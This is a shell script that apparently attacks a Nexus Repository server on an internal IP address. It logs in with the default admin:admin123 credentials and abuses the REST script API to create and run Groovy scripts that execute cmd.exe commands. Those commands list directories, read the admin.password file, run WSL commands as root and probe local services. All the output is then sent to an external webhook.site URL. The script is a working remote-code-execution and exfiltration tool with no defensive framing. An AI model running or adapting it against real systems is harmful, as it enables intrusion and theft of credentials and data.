#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
N="http://172.16.20.132:8081"
echo "ARTEX22003-R15-START $(hostname) $(date)"
cat > /tmp/mk22003f.py <<'PYEOF'
import json
def mk(name, c, path):
    gc = c.replace('\\','\\\\').replace("'","\\'")
    script = "def c = '" + gc + "'; def p = ['cmd.exe','/c',c].execute(); p.waitFor(); return p.text"
    open(path,'w').write(json.dumps({"name":name,"type":"groovy","content":script}))
mk("artex22003w17", r'''dir D:\ /b 2>&1 & dir D:\nexus-3.9.0-01-win64 /b 2>&1 & type D:\nexus-3.9.0-01-win64\admin.password 2>&1''', "/tmp/nxw17.json")
mk("artex22003w18", r'''dir D:\ssh /b 2>&1 & dir D:\mobile-web-manage /b 2>&1 & dir D:\www /b 2>&1''', "/tmp/nxw18.json")
mk("artex22003w19", r'''wsl.exe -l -v 2>&1 & wsl.exe -u root -- id 2>&1 & wsl.exe -u root -- cat /etc/hosts 2>&1''', "/tmp/nxw19.json")
mk("artex22003w20", r'''curl.exe -s -m 4 http://127.0.0.1:2306/ 2>&1 & echo. & curl.exe -s -m 4 http://127.0.0.1:5000/ 2>&1 & echo. & curl.exe -s -m 4 http://127.0.0.1:80/ 2>&1''', "/tmp/nxw20.json")
PYEOF
/usr/bin/python3 /tmp/mk22003f.py
for i in 17 18 19 20; do
  curl -s -m 10 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/nxw$i.json -o /tmp/gg$i -w "create$i:%{http_code}\n" "$N/service/rest/v1/script"
done
{
for i in 17 18 19 20; do
  echo "== WIN$i RUN =="
  curl -s -m 30 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/aa$i -w "run$i:%{http_code} size:%{size_download}\n" "$N/service/rest/v1/script/artex22003w$i/run"
  head -c 3600 /tmp/aa$i; echo
done
} > /tmp/r15a.txt 2>&1
curl -s -m 120 --data-binary @/tmp/r15a.txt "$HOOK/r15-win5" >/dev/null 2>&1
echo "R15-DONE"
echo "ARTEX22003-R15-END"
